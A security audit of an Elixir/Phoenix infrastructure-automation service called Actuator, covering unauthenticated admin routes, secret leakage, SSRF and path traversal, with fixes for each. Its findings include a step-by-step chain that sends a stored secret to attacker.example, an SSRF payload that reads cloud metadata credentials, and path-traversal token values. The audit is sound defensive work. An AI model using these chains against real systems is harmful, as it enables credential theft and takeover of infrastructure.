# Actuator — Security Analysis

Forensic, read-only review of the Actuator application at commit `fc24a05` (working tree has an unstaged `mix.lock` bump). Scope: `lib/`, `test/`, `config/`, `priv/`, `docs/`, `demo/`, `rel/`, `README.md`, `mix.exs`, `mix.lock`. Vendored code under `deps/` was read only where Actuator's use of it creates the risk (Mint, Req, Phoenix logger, `Comn.Secrets.Local`, `ExCpn.Expr`). Nothing was executed against the application; every claim below comes from tracing source.

Reviewed: 2026-12-03.

## Executive summary

Actuator is a machine that turns HTTP requests into changes on production infrastructure using stored credentials. Its only access control is a Bearer check on one route (`POST /t/:name`) and one on `/channel/*`. Everything else is open, on every interface:

- The admin plane (runtime and authoring LiveViews) has no authentication. Anyone who reaches the port can create or edit API specs, point any stored secret at any host, bind operations to the deployed version, inject tokens that fire real changes, issue caller credentials, delete transducers and their before-states, and accept/approve/deploy policy.
- "Principals" are a dropdown. The acting principal is a client-supplied string; separation of duties, `approve_relax` and `restore` are decorative.
- Run results, detection bodies, target responses and full journals are readable without a credential by sequential job id.
- The stated secret invariant does not hold. A secret value containing any non-printable-ASCII byte is copied verbatim by Mint into an error that Actuator writes to the journal, the job result (served unauthenticated), the snapshot table and telemetry. Separately the form's `secret_value` is logged at debug level and streamed to every browser in dev.

PRD §7 says "The prototype's absence of authentication ends with Release 1." Every Release 1 slice is merged; that line item is not done. Until it is, this service must not be reachable by anyone who is not already trusted with every credential it holds.

## Severity summary

| ID | Severity | Title |
| --- | --- | --- |
| C-1 | CRITICAL | No authentication on the admin plane; endpoint bound to `0.0.0.0` |
| C-2 | CRITICAL | Principal identity is self-asserted; capability and SoD checks are decorative |
| C-3 | CRITICAL | Any stored secret can be sent to any host (including the channel credential) |
| H-1 | HIGH | Secret value leaks into journal, job result, snapshot row and telemetry via Mint header error |
| H-2 | HIGH | Unauthenticated read of runs, detection bodies, target responses, journals |
| H-3 | HIGH | Unrestricted outbound requests: SSRF, plaintext HTTP, redirects |
| H-4 | HIGH | Path traversal and parameter injection on slot-less bindings; detection validation fails open |
| H-5 | HIGH | Channel deploy bypasses every runtime-side approval control |
| H-6 | HIGH | Deployed versions and bound specs are mutable without approval |
| H-7 | HIGH | Arbitrary directory write via the authoring `artifacts_dir` field |
| H-8 | HIGH | Unauthenticated deletes destroy before-states and run records (undo and evidence) |
| H-9 | HIGH | Unauthenticated resource exhaustion: 128 MB body parser before auth, 64 MB uploads, unbounded WS frames |
| H-10 | HIGH | Dev mode exposes LiveDashboard, debug errors and a live server-log stream on all interfaces |
| M-1 | MEDIUM | `secret_value` reaches logs, crash reports and re-rendered HTML |
| M-2 | MEDIUM | Journal tamper-evidence is an unkeyed hash chain; lineage is unsigned |
| M-3 | MEDIUM | Snapshot, scope and relax gate depend on an author-declared effect; scope fails open |
| M-4 | MEDIUM | Worker and queue starvation by any single caller |
| M-5 | MEDIUM | Erlang distribution cookie baked into the container image |
| M-6 | MEDIUM | TLS entirely delegated to a proxy the app does not enforce |
| M-7 | MEDIUM | No Host allow-list: DNS rebinding reads unauthenticated GET endpoints |
| M-8 | MEDIUM | XML and YAML parsers run with default (unsafe) options |
| M-9 | MEDIUM | ReDoS and fail-open in YANG `pattern` validation |
| L-1 | LOW | Transducer name enumeration |
| L-2 | LOW | Any caller can confirm any job of the transducer |
| L-3 | LOW | Restore lock keyed on job id as requester: concurrent restores of one job both proceed |
| L-4 | LOW | Internal error detail returned to callers and pages |
| L-5 | LOW | Channel credential lifecycle: no rotation, boot crash on seed change, symlink-following write |
| L-6 | LOW | Secret-at-rest construction: no KDF, AAD not bound to name, no key versioning |
| L-7 | LOW | SQLite files world-readable; dropped `auth_header` plaintext may persist in free pages |
| L-8 | LOW | Telemetry: unbounded tag cardinality and full journal payloads in metadata |
| L-9 | LOW | Rejected-body field names are journaled |
| L-10 | LOW | Supply chain: git deps, path dep, transitive pure-Elixir crypto, unpinned images |
| L-11 | LOW | Channel client crashes on a malformed cursor header |
| I-1 | INFORMATIONAL | Documentation contradicts code and PRD on authentication and secrets |
| I-2 | INFORMATIONAL | Demo lamp server listens on all interfaces, unbounded reads, string-built JSON |
| I-3 | INFORMATIONAL | CSP keeps `style-src 'unsafe-inline'` |
| I-4 | INFORMATIONAL | Controls that are done right |

Totals: 3 CRITICAL, 10 HIGH, 9 MEDIUM, 11 LOW, 4 INFORMATIONAL.

## 1. Authentication System

### What exists

| Surface | Mechanism | Where |
| --- | --- | --- |
| `POST /t/:name` (detections, confirmations, corroborations) | `Authorization: Bearer <token>`; SHA-256 lookup bound to the transducer | `lib/actuator_web/plugs/caller_auth.ex:19-31`, `lib/actuator/callers.ex:34-39` |
| `/channel/*` (deploy, journal, versions) | `Authorization: Bearer <channel credential>`, `Plug.Crypto.secure_compare` | `lib/actuator_web/plugs/channel_auth.ex:12-23` |
| `/admin/*` LiveViews, `/admin/api_specs/:id/source` | None | `lib/actuator_web/router.ex:16-17, 46-81` |
| `GET /t/openapi.json`, `/t/:name/jobs/:id`, `/journal`, `/detections/:id/journal`, `/mttc` | None | `lib/actuator_web/router.ex:88-96` |
| `GET /labels/:label` | None (by design, PR-06) | `lib/actuator_web/router.ex:106-110` |
| LiveView socket `/live` | Session cookie carries only the CSRF token; no identity | `lib/actuator_web/endpoint.ex:23-32` |

Caller tokens are 256-bit random, URL-safe base64, shown once, stored as unsalted SHA-256 (`lib/actuator/callers.ex:17-30, 57`). For 256-bit random input, unsalted SHA-256 is adequate. Revocation sets `revoked_at` and the lookup refuses revoked rows. There is no expiry and no last-used tracking.

There is no login flow, no user store with credentials, no session identity, no logout. Session cookie (`lib/actuator_web/endpoint.ex:23-28`): signed, not encrypted, `SameSite=Lax`, no `secure: true`. It holds only the CSRF token, so the missing `Secure` flag matters little today and will matter the day identity is added.

### C-1 No authentication on the admin plane; endpoint bound to `0.0.0.0` (CRITICAL)

`lib/actuator_web/router.ex:16-17` states the design: "No authentication. Reaching the port is the credential." `config/runtime.exs:45-47` binds every environment to `{0, 0, 0, 0}`. `rel/Containerfile:268` exposes 4000. The only gate on admin routes is `ActuatorWeb.Plugs.Role` (`lib/actuator_web/plugs/role.ex:17-23`), which hides routes by deployable, not by person.

Anyone who can open a TCP connection to the port can, with no credential:

- Inject a token that runs the deployed transducer against real enforcement points, bypassing caller auth, data-model validation and the queue bound: `lib/actuator_web/live/transducer_live/show.ex:296-310` (`Jobs.enqueue/2` at line 301).
- Issue a caller credential for any transducer and receive the token (`show.ex:239-251`), then use it on the listener and for corroboration.
- Revoke any caller by id, unscoped to the page's transducer (`show.ex:253-254`).
- Create or edit API specs, base URLs and secret names, and store new secret values (`lib/actuator_web/live/api_spec_live/form.ex:213-241`).
- Bind or unbind operations on the deployed version (`show.ex:262-293`).
- Create or edit transducers, which auto-deploy as `system` (`lib/actuator_web/live/transducer_live/form.ex:135-160`, `lib/actuator/transducers.ex:43-88`).
- Delete transducers, specs and YANG modules (`transducer_live/index.ex:96`, `api_spec_live/index.ex:95`, `yang_module_live/index.ex:92`).
- On an authoring node: accept policy, approve, deploy over the channel (`lib/actuator_web/live/authoring_live.ex:82-101`, `lib/actuator_web/live/deployments_live.ex:39-85`).
- Approve a paused relax or restore a contained run, subject only to the dropdown (C-2).

This is remote, unauthenticated control of every firewall, cloud account and cluster the instance holds credentials for. "The network decides" is not a control the code can verify, and the code actively undermines it by binding all interfaces in dev, test and prod.

Recommendation: implement §7 now. `mix phx.gen.auth` (or an OIDC/mTLS front) for the admin plane, a `live_session` `on_mount` that loads `current_scope` and refuses unauthenticated sockets, and `ip: {127, 0, 0, 1}` as the default bind with an explicit opt-in for wider.

### C-2 Principal identity is self-asserted; capability and SoD checks are decorative (CRITICAL)

The principal that `Principals.can?/2` checks is whatever string the browser sends:

- Runs page: `acting/1` reads `socket.assigns.principal.params["name"]`, set verbatim by the `"principal"` event (`lib/actuator_web/live/runs_live/show.ex:43-47`), then passed to `Jobs.approve_relax/2` and `Jobs.restore/3` (`show.ex:49-89`). The select's options constrain the UI, not the event payload.
- Deployments page: same pattern (`lib/actuator_web/live/deployments_live.ex:35-40`) feeding `Versions.approve/2`.
- Authoring accept: `author = accept["author"]` from the form (`lib/actuator_web/live/authoring_live.ex:83`), never checked against the principal table or the `author` capability.

Consequences:

- Separation of duties (PR-14, "a principal cannot approve their own version") is defeated by changing the dropdown between Accept and Approve.
- `system` holds `approve` (`priv/repo/migrations/20261203055926_system_capabilities.exs:6`). A version authored as `system` skips the dry-run and scenario gates (`lib/actuator/versions.ex:124`) and the own-version rule (`versions.ex:87`). Since `author` is a free form field, any author can claim to be `system`.
- `restore` and `approve_relax` are "never granted by default", which is the only reason those two buttons do nothing today. The first time an operator grants them to anyone, every visitor holds them.

Recommendation: derive the acting principal from the authenticated session only; remove "Acting as" and the free `author` field; make `system` unable to approve anything a human authored and unable to be claimed through any UI or channel path.

### C-3 Any stored secret can be sent to any host (CRITICAL)

Secrets are not bound to a destination. An `ApiSpec` row carries a free `base_url` and a free `secret_name` (`lib/actuator/api_specs/api_spec.ex:39-52`); the enforcement edge unlocks whatever `secret_name` names and sends it as `authorization` to `base_url <> path` (`lib/actuator/transducers/action.ex:332-349, 362-370`). Setting `secret_name` to an existing name does not require knowing the value (`lib/actuator/api_specs.ex:82-95` only writes when a value is supplied).

Attack chain, unauthenticated, using only C-1:

```text
1. /admin/api_specs/new: source = any OpenAPI doc, base_url = https://attacker.example,
   secret_name = channel            (or any production secret name; names are shown
                                     on /admin/api_specs/:id with an "exists" marker)
2. /admin/transducers/:id: bind a transition to an operation of that spec
3. /admin/transducers/:id: "inject" {}       -> Jobs.enqueue -> Action.perform
4. attacker.example receives  authorization: <plaintext secret>
```

With the `channel` secret the attacker then holds the channel credential and can deploy arbitrary bundles over `/channel/deploy` from anywhere that reaches the port (`lib/actuator/channel.ex:25-35`). The same works by editing the `base_url` of an existing, legitimately bound spec, which silently redirects every future real call and its credential.

Recommendation: bind each secret to an allow-list of origins (scheme + host + port) recorded when the secret is stored; refuse to send it anywhere else; make `base_url`/`secret_name` of a bound spec immutable (see H-6); never let a spec reference the `channel` secret.

## 2. Authorization

### Route protection matrix

| Route | Role gate | Credential | Notes |
| --- | --- | --- | --- |
| `/admin/authoring`, `/admin/deployments` | authoring | none | C-1, C-2, H-7 |
| `/admin/transducers*`, `/admin/runs*`, `/admin/api_specs*`, `/admin/yang_modules*`, `/admin/listener` | runtime | none | C-1, C-3, H-6, H-8 |
| `GET /admin/api_specs/:id/source` | runtime | none | dumps stored spec source |
| `GET /t/openapi.json` | runtime | none | lists every enabled transducer and its schema |
| `GET /t/:name/jobs/:id`, `/journal`, `/detections/:id/journal`, `/mttc` | runtime | none | H-2 |
| `POST /t/:name` | runtime | caller Bearer | correct binding to transducer |
| `/channel/*` | runtime | channel Bearer | H-5 |
| `GET /labels/:label` | both | none | by design; labels are UUIDv4 |
| `/dev/dashboard`, `/dev/mailbox` | dev only | none | H-10 |

Authorization inside the authenticated routes:

- Callers are scoped to one transducer (`lib/actuator/callers.ex:34-39`). Any caller of a transducer may confirm any of its jobs (L-2) and corroborate any paused relax; corroboration counts distinct caller names (`lib/actuator/jobs.ex:160-203`). Since callers are issued from the unauthenticated admin page, the "two independent callers" requirement of PR-08 reduces to "visit the page twice".
- The channel credential is all-or-nothing: deploy any transducer, read the whole journal of every transducer (`lib/actuator_web/controllers/channel_controller.ex:75-85`).

### H-5 Channel deploy bypasses every runtime-side approval control (HIGH)

`ChannelController.deploy/2` (`lib/actuator_web/controllers/channel_controller.ex:24-59`) checks one thing: that the body's `approved_by` string names a local principal holding `approve`. `system` always does. Then `Versions.import/2` (`lib/actuator/versions.ex:290-316`) creates the draft with the bundle's `author` (`lib/actuator/artifacts.ex:214`, defaulting to `"unknown"`) and `mark_approved/2` (`versions.ex:352-356`) writes `status: "approved"` directly, skipping `Versions.approve/2` entirely. On the runtime, therefore:

- No dry-run or scenario check (the bundle's `dry-run.tcl` and `scenario-results.tcl` are stored, not evaluated).
- No own-version check (`author == approved_by` is accepted).
- No `no_snapshot` check: a bundle may bind `tighten`/`relax` with no snapshot by declaring `observe`, or carry anything `bind/6` accepts.
- The bundle's `manifest.tcl` `secret` lines (`artifacts.ex:179-189`) choose which runtime secret each carried spec uses, and a new spec's `base_url` defaults to the bundle's own `servers[0].url` (`api_spec.ex:174-180`). An authoring environment can therefore direct any runtime secret to any host (C-3 by another door).
- Lineage (`lineage.json`) is verified only for internal hash consistency (`channel_controller.ex:148-158`); it is not signed, so the channel holder can fabricate it (M-2).

The PRD frames the channel as authenticating "the environment, not the person". The runtime then trusts that environment's claims about people. Treat the channel credential as equivalent to full runtime control plus every secret.

Recommendation: re-run `Versions.approve/2`'s checks on import; refuse `approved_by: "system"` and `approved_by == author` over the channel; never let a bundle choose a secret binding (secret mapping is runtime configuration); sign bundles and lineage with a per-environment key and verify on import.

### H-6 Deployed versions and bound specs are mutable without approval (HIGH)

PR-14/PR-19 say what was approved is what runs. The code provides three ways around that:

- `Transducers.bind/6` and `unbind/1` on a `%Transducer{}` act on `Versions.current/1`, the deployed version (`lib/actuator/transducers.ex:161-191`), wired to the admin page (`lib/actuator_web/live/transducer_live/show.ex:262-293`). Effect defaults to `observe`, no snapshot, no slots (H-4).
- The legacy create/update path creates, approves and deploys as `system` in one transaction (`transducers.ex:43-54, 81-88`).
- `ApiSpecs.update_api_spec/2` changes a bound spec in place (`lib/actuator/api_specs.ex:26-27`), from the edit form (`api_spec_live/form.ex:217-227`). Only `upsert_content/3` supersedes bound rows. Source, `base_url` and `secret_name` of a deployed version's specs can therefore change underneath it, and the manifest's spec hashes become fiction.

Recommendation: make versions and every spec they bind immutable after approval (DB-level: no update path, `ON DELETE RESTRICT`); remove the legacy create path from runtime builds.

## 3. CORS / Origin Policy

- No CORS plug is configured anywhere; no `Access-Control-Allow-*` headers are emitted. Browsers will refuse cross-origin reads of the JSON API, which is the correct default.
- LiveView/WebSocket origin: prod relies on Phoenix's default `check_origin: true`, compared against `url: [host: PHX_HOST || hostname]` (`config/runtime.exs:45-47`). Dev sets `check_origin: false` (`config/dev.exs:19`).
- `put_secure_browser_headers` with a CSP of `default-src 'self'; script-src 'self'; ... frame-ancestors 'none'` on the browser pipeline (`lib/actuator_web/router.ex:29-32`). JSON pipelines get no security headers; acceptable for JSON.
- `protect_from_forgery` is on for the browser pipeline (`router.ex:26`); there are no non-LiveView browser POST routes.

The problem is not CORS but the absence of a Host check (M-7) and the dev origin bypass (H-10). With no authentication, CSRF protections guard nothing an attacker could not do directly.

### M-7 No Host allow-list: DNS rebinding reads unauthenticated GET endpoints (MEDIUM)

Phoenix does not validate the `Host` header, and nothing in `lib/actuator_web/endpoint.ex` does either. A page on an attacker domain that rebinds to the operator's internal address becomes same-origin with Actuator in the operator's browser and can read every unauthenticated GET (H-2: job tokens and results, journals, `/admin/api_specs/:id/source`, `/t/openapi.json`). In prod, LiveView mutations are blocked by `check_origin`; in dev (`check_origin: false`) the rebound page can drive the whole admin plane.

Recommendation: a plug early in the endpoint that rejects requests whose `Host` is not the configured host (and `localhost` only in dev).

## 4. Input Validation

### Flow of untrusted input to sensitive operations

```text
caller body ──> Plug.Parsers (1 MB on /t) ──> CallerAuth ──> DataModel.validate (if a YANG trigger exists)
           ──> Jobs.enqueue_detection (token stored, journaled) ──> ExCpn net
           ──> Action.perform: Template.fill (slots)  |  fill_path + payload (no slots)
           ──> Req to spec.base_url <> path, authorization: <secret>
           ──> response body ──> journal, job.result, snapshots.before ──> GET /t/:name/jobs/:id
```

No command execution path takes request data. The only `System.cmd` calls are `git -C <configured catalog path> pull|rev-parse` (`lib/actuator/authoring/catalog.ex:65, 77`), with fixed argv and a config-sourced path. The CPN expression language is a hand-written interpreter (`deps/ex_cpn/lib/ex_cpn/expr.ex`), not `Code.eval`; its lexer's `String.to_atom` is limited to a fixed operator set. No SQL is built by string (section 10).

### H-3 Unrestricted outbound requests: SSRF, plaintext HTTP, redirects (HIGH)

`base_url` is any string (`lib/actuator/api_specs/api_spec.ex:39-52, 174-180`), concatenated with the path (`lib/actuator/transducers/action.ex:336`). There is no scheme check, no host allow-list, no block on loopback, link-local (`169.254.169.254`), RFC 1918, or the instance's own port. Req follows up to 10 redirects by default (`deps/req/lib/req/steps.ex:1440-1483`); Actuator does not set `redirect: false`, so even an allow-listed host can bounce the request inward (Req does drop `authorization` on cross-origin redirects unless `redirect_trusted`).

The full response body is journaled as `action.response` (`action.ex:296-297`), stored in `job.result` and `snapshots.before`, and served unauthenticated (H-2). That is a read-SSRF: point a spec at `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>`, inject a token, read the cloud credentials from `/t/<name>/jobs/<id>`.

NFR-05 requires TLS on outbound calls and that verification "cannot be turned off per spec in production builds". `http://` base URLs are accepted in every build, so credentials and changes can travel in clear.

Recommendation: validate `base_url` on save and at call time (https only in prod, resolved-IP deny-list for loopback/link-local/private unless explicitly allowed per spec by an authenticated admin), set `redirect: false`, and cap the response size stored.

### H-4 Path traversal and parameter injection on slot-less bindings; detection validation fails open (HIGH)

With slot bindings, `Template.fill/3` percent-encodes path and query values (`lib/actuator/authoring/template.ex:136-150`). Without them (the legacy path and every admin-page binding, H-6), `Action.shape/4` falls to `fill_path/2`, which substitutes the raw token value into the path with `String.replace` and no encoding (`lib/actuator/transducers/action.ex:268-271, 351-356`), then sends every remaining token key as query or JSON body (`action.ex:358-359`). A caller controls the token, so:

- `{"id": "../../admin/users"}` rewrites the target path; `?`, `#`, `%2F` are equally available.
- Any extra key (`"role": "admin"`, `"force": true`) is forwarded to the enforcement point as a request parameter.

Validation that would stop this is optional and fails open:

- No current version or no YANG import: validation is skipped (`lib/actuator_web/controllers/transducer_controller.ex:137-148`). The legacy path produces exactly such versions.
- Any YANG type the validator does not know (unions, `decimal64`, `bits`, `leafref`, unknown typedefs) is admitted as-is, including nested objects (`lib/actuator/data_model.ex:178`).
- A `pattern` that fails to compile is skipped (`data_model.ex:182-193`, M-9).
- The admin "inject" path bypasses validation entirely (`transducer_live/show.ex:301`).

Recommendation: delete the slot-less request shape; require slots for every binding; reject a detection when no data model exists; treat unknown types as violations.

### M-3 Safety controls depend on an author-declared effect; scope fails open (MEDIUM)

Snapshot, scope and the relax gate all key on `binding.effect`. `observe` requires no snapshot (`lib/actuator/transducers/binding.ex:101-118`), so `in_scope/3` returns `:ok` (`lib/actuator/transducers/action.ex:211`) and no gate applies (`action.ex:96-99`). Nothing ties `observe` to a safe HTTP method; a `POST`/`DELETE` bound as `observe` changes infrastructure with no before-state, no label check and no reversal. The admin bind path defaults to `observe`.

Scope itself: `in_scope(_, nil, _)` passes when the version has no label (`action.ex:212`), and `Scope.carries?/2` accepts the label anywhere in the snapshot, as any map key, value or list element (`lib/actuator/transducers/scope.ex:11-19`). A target whose GET reflects caller-supplied data (search endpoints, echoing IDs, descriptions) can be made to "carry" the label; labels are disclosed by the unauthenticated journal export (H-2).

Recommendation: derive effect from the method (any non-GET is a change), require a snapshot and scope for every change, and match the label only at declared tag/label paths per provider.

### M-9 ReDoS and fail-open in YANG `pattern` validation (MEDIUM)

`DataModel.validate/2` compiles each YANG `pattern` with PCRE on every request and applies it to caller strings up to the 1 MB body limit (`lib/actuator/data_model.ex:182-193`). An author pattern with nested quantifiers (`(a+)+$`) gives any caller a CPU lock per request. A pattern that does not compile is silently skipped. `ExYang.parse/1` also runs per request (`data_model.ex:33`).

Recommendation: compile patterns once at deploy, reject uncompilable ones at deploy, bound string length before matching, and translate XSD regex properly instead of passing it to PCRE.

### M-8 XML and YAML parsers run with default (unsafe) options (MEDIUM)

- Catalog SVG symbols are parsed with `:xmerl_scan.string(..., quiet: true)` (`lib/actuator/authoring/catalog.ex:137`). Default xmerl resolves external entities from the filesystem and creates an atom for every element and attribute name. A catalog SVG with a `SYSTEM "file:///..."` entity inside `<title>` passes the element allow-list, its expansion is re-serialised into the context map (`catalog.ex:199-206`), stored on the version and shipped in bundles. The catalog is pulled from a remote git repository (PR-16), so this is a supply-chain input. Pass `allow_entities: false` (or a refusing `fetch_fun`) and `{acc_fun, ...}`/name validation to avoid atom creation, or use a parser that does neither.
- OpenAPI YAML is read by `YamlElixir`/yamerl (`lib/actuator/api_specs/api_spec.ex:78`) with default options. Alias/anchor expansion and documents up to 64 MB (`config/config.exs:20`) give an unauthenticated user (C-1) a CPU and memory lever; `DocumentCache` then pins up to 8 decoded documents in `:persistent_term` (`lib/actuator/api_specs/document_cache.ex:316-370`), and every erase triggers a global literal-area scan.

## 5. WebSocket / Real-time Security

- `/live` socket: websocket and longpoll, `connect_info: [session: ...]` (`lib/actuator_web/endpoint.ex:30-32`). There is no `connect/3` authentication; `live_session` `on_mount` hooks check only the node role (`lib/actuator_web/plugs/role.ex:29-43`). Any client with a CSRF token from any page load can mount every admin LiveView.
- Origin: default `check_origin` in prod (host from `PHX_HOST`); `check_origin: false` in dev (`config/dev.exs:19`).
- Frame size: Phoenix's websocket `max_frame_size` defaults to infinity (`deps/phoenix/lib/phoenix/endpoint.ex:1053-1054`) and the endpoint does not set it. Every keystroke on the authoring page re-sends the whole document and re-derives the projection (`lib/actuator_web/live/authoring_live.ex:68-70`). Part of H-9.
- PubSub: runs pages subscribe per transducer and to `runs` (`lib/actuator/jobs.ex:660-664`); every job struct, including token and result, is pushed to any connected admin page. With no auth, anyone watching `/admin/runs` sees every detection in real time.
- Uploads: `allow_upload(:file, accept: :any, max_file_size: 64_000_000, auto_upload: true)` on three forms (`api_spec_live/form.ex:101-107`, `transducer_live/form.ex`, `yang_module_live/form.ex`), unauthenticated.
- Dev: `/phoenix/live_reload/socket` with `web_console_logger: true` (`config/runtime.exs:51-53`) and `reloader.enableServerLogs()` (`assets/js/app.js:58-61`) forward server logs to every browser that loads a page (H-10).

## 6. Secret Management

### Inventory

| Secret | Storage | Default / source | Rotation |
| --- | --- | --- | --- |
| `SECRET_KEY_BASE` | env (prod), committed literal (dev/test) | `config/dev.exs:22`, `config/test.exs:27` | manual |
| `ACTUATOR_SECRETS_SEED` | env (prod), committed literal (dev/test) | `config/runtime.exs:94-100`, `config/dev.exs:76`, `config/test.exs:51` | none; changing it orphans every secret |
| API credentials | `secrets.locked` (ChaCha20-Poly1305 blob) | API spec form | overwrite by name |
| Channel credential | `secrets` row `channel`, plus plaintext channel file (0600) | generated on first use (`lib/actuator/channel.ex:25-35`) | none |
| Caller tokens | SHA-256 in `callers.token_hash` | admin page | re-issue by name |
| LiveView signing salt, session signing salt | committed literals | `config/config.exs:39`, `endpoint.ex:26` | n/a (salts, not secrets) |
| Erlang cookie | release `releases/COOKIE` in the image | generated at `mix release` | none (M-5) |

### Verification of the stated invariant

Invariant: a secret value never reaches the DB in clear, a job result, the journal, logs or telemetry.

| Sink | Holds? | Evidence |
| --- | --- | --- |
| DB in clear | Yes for the normal path | `Secrets.put/2` locks before insert (`lib/actuator/secrets.ex:17-30`); `secret_value` is virtual and redacted (`api_spec.ex:24`); `store/1` clears it (`api_specs.ex:82-91`). Fails via H-1 (`snapshots.restore_error`). |
| Journal | No | H-1 |
| Job result | No | H-1 |
| Telemetry | No | H-1 (`[:actuator, :transducer, :failed]` metadata `reason`; `[:actuator, :journal, :recorded]` carries the event) |
| Logs | No | M-1 (debug event logging, crash reports); H-10 streams them to browsers in dev |
| Request headers in journal | Yes | `request_data/3` excludes headers (`action.ex:305-312`) |
| Secret name only in errors | Yes for `{:secret, ...}` | `jobs.ex` `outcome({:secret, name, _})`, `reversal.ex:92` |

Rejected request bodies: 401 journals `%{}` (`caller_auth.ex:37`), 413 journals the caller name (`body_limit.ex:25-27`), 503 the caller name, 422 the caller and up to 50 field names (`transducer_controller.ex:61-64`). Values are never journaled; field names are (L-9). The invariant holds in substance.

### H-1 Secret value leaks into journal, job result, snapshot row and telemetry via Mint header error (HIGH)

Mint validates outgoing header values: any byte outside printable ASCII, space and tab raises `{:invalid_header_value, name, value}` carrying the full value (`deps/mint/lib/mint/http1/request.ex:71-80`, formatted with the value at `deps/mint/lib/mint/http1.ex:1457-1460`). The secret is sent as the `authorization` header value (`action.ex:366-367`). A secret with a non-ASCII byte (a smart quote, a non-breaking space or a stray control character from a password manager or a vendor console) produces `{:error, %Mint.HTTPError{reason: {:invalid_header_value, "authorization", <secret>}}}`, and Actuator writes `inspect(reason)` to:

- the journal, topic `action.failed` (`lib/actuator/transducers/action.ex:299-300`), immutable by design and exported unauthenticated (H-2);
- `job.result["error"]` via `outcome({:transport, why})` (`lib/actuator/jobs.ex:615`), served by `GET /t/:name/jobs/:id`;
- `snapshots.restore_error` and the run's `left_in_effect` when the failure happens during reversal (`lib/actuator/jobs/reversal.ex:91`, `lib/actuator/jobs/snapshot.ex:70-71`);
- telemetry metadata `reason` (`lib/actuator/transducers/telemetry.ex:27-33`).

The secret is never validated on entry. Recommendation: validate secret values as header-safe on save; never `inspect/1` transport errors into persistent records (map them to a fixed vocabulary of reasons); scrub any value equal to a resolved secret from errors before they leave `Action`.

### M-1 `secret_value` reaches logs, crash reports and re-rendered HTML (MEDIUM)

- No `:filter_parameters` is configured; Phoenix's default is `["password"]`, matched as a substring of the key (`deps/phoenix/lib/phoenix/logger.ex:180-210`). The key is `secret_value`. LiveView logs every `handle_event` with its parameters at `:debug` (`deps/phoenix_live_view/lib/phoenix_live_view/logger.ex:158-165`). Every keystroke in the "Secret value" field fires `validate` (`api_spec_live/form.ex:24, 200-211`), so the value is logged in clear on every keypress wherever the level is `:debug` (all of dev; prod is `:info` today, one config line from leaking).
- The `save` handler keeps the raw params on error (`api_spec_live/form.ex:225-226, 238-239`), so `<input type="password" value={...}>` re-renders the secret into the DOM (`lib/actuator_web/components/core_components.ex:179`; `normalize_value/2` passes password values through). The help text promises it is "never shown again".
- The value lives in the LiveView process's assigns until the page navigates. A crash in that process logs the last message (the channel frame containing the urlencoded form) at `:error` in every environment. LiveDashboard (dev) shows process state.

Recommendation: `config :phoenix, :filter_parameters, ["password", "secret", "token", "credential"]`; drop `secret_value` from params and changeset in every branch, not just `validate`; set `log: false` or a custom level on that LiveView.

### Channel credential

Generated with 32 bytes from `:crypto.strong_rand_bytes` (`lib/actuator/channel.ex:31`), compared with `secure_compare` (`channel_auth.ex:14`). Written in plaintext to the channel file for colocated discovery (`lib/actuator/channel/announce.ex:23-31`). That file is outside the invariant's list but is a plaintext copy of the most powerful credential in the system; its protection is mode 0600 and the directory's ownership. See L-5 for lifecycle defects.

## 7. File Operations

| Operation | Path source | Risk |
| --- | --- | --- |
| `Artifacts.write/3` | `artifacts_dir` form field, joined with the transducer name (`authoring_live.ex:84-85`, `session.ex:291-305`, `artifacts.ex:132-149`) | H-7 |
| `Artifacts.load/1` (dir) | not reachable from the web; only the map form is used by the channel (`channel_controller.ex:111`) | none today |
| `Catalog.load/1` | configured path (`catalog.ex:36-60, 91-114`) | M-8 (content), not path |
| Channel file write/read/rm | config (`announce.ex:23-43`, `client.ex:38-49`) | L-5 |
| LiveView upload consume | temp path from LiveView (`api_spec_live/form.ex:136-138` and siblings) | none (paths are LiveView's own) |
| `mix actuator.verify FILE` | CLI arg | operator tool, fine |

Bundle paths for specs and modules are built from names: `specs/<name>.json` (spec names validated `^[a-z0-9][a-z0-9-]*$`, `api_spec.ex:29, 43-45`), `scenarios/<transducer>.feature` (validated, `transducer.ex:225, 251-254`), `data-model/<module>.yang` (YANG module name from `ExYang.parse`, not validated against a safe character set; not shown to be exploitable, but the write path trusts it).

### H-7 Arbitrary directory write via the authoring `artifacts_dir` field (HIGH)

The Accept form exposes "Artifacts directory" as a free text input (`lib/actuator_web/live/authoring_live.ex:352-357`). `handle_event("accept", ...)` passes `Path.join(dir, name)` (`authoring_live.ex:84-85`) to `Session.accept/4`, which calls `Artifacts.write/3` (`lib/actuator/authoring/session.ex:291-305`), which `mkdir_p`s and overwrites every bundle file under it (`lib/actuator/artifacts.ex:132-149`). With C-1 this is an unauthenticated primitive to create directories and plant files (`manifest.tcl`, `action-model.cpn.tcl`, `bindings.tcl`, `lineage.json`, `specs/*.json`, `data-model/*.yang`, `drawings/*.svg`, ...) with partly attacker-controlled content anywhere the BEAM user can write, overwriting same-named files. Repeated accepts fill disks.

Recommendation: the artifacts directory is server configuration, not a form field; resolve the final path and require it to stay under the configured root.

## 8. Dependency Risks

Locked versions (`mix.lock`): phoenix 1.8.17, phoenix_live_view 1.2.15, plug 1.20.4, bandit 1.15.0, req 0.7.5, finch 0.25.0, mint 1.11.0, ecto 3.15.0 / ecto_sql 3.15.0 / ecto_sqlite3 0.27.0 / exqlite 0.43.0 (working tree; committed lock has 3.14.x / 0.26.0), yaml_elixir 2.12.2 / yamerl 0.10.0, jason 1.4.5, swoosh 1.30.0. No package in the lock is known to me as abandoned or carrying an unpatched advisory at these versions; the review did not query an advisory database (none was run, per the read-only constraint). Run `mix hex.audit` and `mix deps.audit` (mix_audit) in CI.

### L-10 Supply chain (LOW)

- Git dependencies `comn`, `ex_cpn`, `ex_yang` (tag `v0.3.0`), `gos_ui`, `busybody_client` are pinned only by `mix.lock` commits (`mix.exs:120, 129-133`). `comn` and `ex_cpn` track a branch; `mix deps.update` takes whatever is on GitHub. These sit on the secret, journal and execution paths.
- `vet_cli` is a path dependency into `~/github/vet` (`mix.exs:134`); dev-only, but a clone cannot build and a different checkout silently changes the toolchain.
- `comn` pulls `kcl`, `salsa20`, `poly1305`, `ed25519`, `curve25519`, `chacha20` (pure-Elixir crypto, not constant-time) plus `gnat`, `nkeys`, `postgrex`, `daisyui` into the runtime. Actuator's secret path uses `:crypto`, not these, but they ship in the release and are one refactor from being used.
- `rel/Containerfile:237, 255` uses `debian:trixie-slim` by tag, Elixir/Erlang from Debian packages (version unpinned), and `mix local.hex --force` from the network at build.
- `mix.lock` is modified and unstaged in the working tree.

